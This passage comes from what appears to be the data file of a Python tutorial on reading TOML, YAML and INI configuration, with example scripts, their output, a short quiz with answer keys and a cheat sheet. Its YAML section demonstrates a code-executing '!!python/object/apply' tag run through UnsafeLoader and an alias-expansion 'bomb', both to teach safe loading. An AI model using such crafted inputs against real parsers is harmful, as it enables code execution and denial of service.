print(load(good, {"SHOP_DATABASE__PORT": "6000", "SHOP_DEBUG": "true", "HOME": "/root"}))
for text in ('name = "shop"\\ntimout = 3\\ndebug = "no"\\n[database]\\nport = 70000\\n', "timeout = 1"):
    try:
        load(text, {})
    except SystemExit as e:
        print(e)`, out: `table lost:  {'database': {'host': 'x'}}
merged:      {'database': {'port': 5432, 'host': 'x'}}
Settings(name='shop', timeout=3.0, debug=False, database=Database(host='db.example', port=5432))
Settings(name='shop', timeout=3.0, debug=True, database=Database(host='db.example', port=6000))
refused:
  database.port: 70000 is not between 1 and 65535
  debug: 'no' is not of type bool
  timout: unknown key
refused:
  settings: a required key is missing
` }, { title: 'PYTHON', name: "yaml_surprises.py", lib: "PyYAML", src: `import json
import yaml

print("--- what a text becomes")
for s in ("no", "on", "3.10", "010", "22:22", "1e3", "2026-05-01", "~", '"no"', "a:b", "a: b"):
    print(f"{s:12} {yaml.safe_load(s)!r}")
print(yaml.safe_load("on: push\\ncountries: [de, se, no]"))
print("written:", yaml.safe_dump({"c": ["no", "3.10", "de"]}).split())

print("--- structure")
doc = yaml.safe_load("""
base: &base {image: shop, retries: 3}
web:
  <<: *base
  retries: 5
copy: *base
text: >
  one
  line
lines: |
  two
  lines
""")
print(doc["web"], "| same object:", doc["copy"] is doc["base"])
print(repr(doc["text"]), repr(doc["lines"]))
print("twice:", yaml.safe_load("timeout: 5\\ntimeout: 60"))
print("documents:", list(yaml.safe_load_all("a: 1\\n---\\nb: 2")))

print("--- danger")
evil = "!!python/object/apply:builtins.print [foreign code runs]"
try:
    yaml.safe_load(evil)
except yaml.constructor.ConstructorError as e:
    print("safe_load:", e.problem)
print("UnsafeLoader: ", end="")
yaml.load(evil, yaml.UnsafeLoader)
bomb = "a0: &a0 [x,x,x,x,x,x,x,x,x]\\n"
bomb += "".join(f"a{i}: &a{i} [{','.join([f'*a{i - 1}'] * 9)}]\\n" for i in range(1, 8))
data = yaml.safe_load(bomb)
print("bomb:", len(bomb), "characters; as JSON up to level 4:", len(json.dumps(data["a4"])), "characters")`, out: `--- what a text becomes
no           False
on           True
3.10         3.1
010          8
22:22        1342
1e3          '1e3'
2026-05-01   datetime.date(2026, 5, 1)
~            None
"no"         'no'
a:b          'a:b'
a: b         {'a': 'b'}
{True: 'push', 'countries': ['de', 'se', False]}
written: ['c:', '-', "'no'", '-', "'3.10'", '-', 'de']
--- structure
{'image': 'shop', 'retries': 5} | same object: True
'one line\\n' 'two\\nlines\\n'
twice: {'timeout': 60}
documents: [{'a': 1}, {'b': 2}]
--- danger
safe_load: could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.print'
UnsafeLoader: foreign code runs
bomb: 350 characters; as JSON up to level 4: 310005 characters
` }, { title: 'PYTHON', name: "keep_comments.py", lib: "tomlkit", src: `import tomllib
import tomlkit

TEXT = """[project]
name = "shop"        # do not rename
version = "1.4.0"

# asked for by accounting
[tool.shop]
rounding = "half-up"
"""
doc = tomlkit.parse(TEXT)
doc["project"]["version"] = "1.4.1"
new = tomlkit.dumps(doc)
print(new)
changed = [(a, b) for a, b in zip(TEXT.splitlines(), new.splitlines()) if a != b]
print("changed lines:", changed)
print("tomllib reads the same:", tomllib.loads(new)["project"])`, out: `[project]
name = "shop"        # do not rename
version = "1.4.1"

# asked for by accounting
[tool.shop]
rounding = "half-up"

changed lines: [('version = "1.4.0"', 'version = "1.4.1"')]
tomllib reads the same: {'name': 'shop', 'version': '1.4.1'}
` }],
  quiz: [["`countries: [de, no]` in YAML, loaded with PyYAML. What is the second entry?",["The text 'no'","`False`","`None`"],1,"PyYAML follows YAML 1.1, where no, off, yes and on are truth values. Quotes help."],["Why does `tomllib.load` want a file opened with \"rb\"?",["TOML is a binary format","Because it is faster","TOML is always UTF-8, and the parser decodes it itself"],2,"In text mode the encoding could depend on the computer. A text file raises a TypeError."],["`timout = 5` stands in the TOML file, your program reads `timeout`. Who notices?",["Only a check that refuses unknown keys","`tomllib`","Python, with a KeyError"],0,"The grammar is fine, and the default silently applies."]],
  cheat: ["`with open(\"x.toml\", \"rb\") as f: tomllib.load(f)`; error: `tomllib.TOMLDecodeError` with line and column.","TOML: `[a.b]` table, `[[a]]` list of tables, `'…'` literally, no null, dates are a type. Simple keys first.","Write: `tomli_w.dumps(d)`; change and keep comments: `tomlkit`; for YAML `ruamel.yaml`.","YAML: `yaml.safe_load(f)`, `yaml.safe_load_all(f)`, `yaml.safe_dump(d, sort_keys=False)`. Never `yaml.load` with `Loader`.","Quote in YAML: `no on yes off 3.10 010 22:22`, dates, hashes, everything with `: ` or ` #`.","`cfg.getint(\"db\", \"port\")`, `getboolean`, `fallback=`; `%` → `%%` or `interpolation=None`; check `cfg.read(…)`.","Order: defaults < file < environment < command line; merge level by level.","Check once, unknown keys are errors, then a frozen object. Secrets never in the file."],
}),
/* == end toml-yaml-ini == */
};
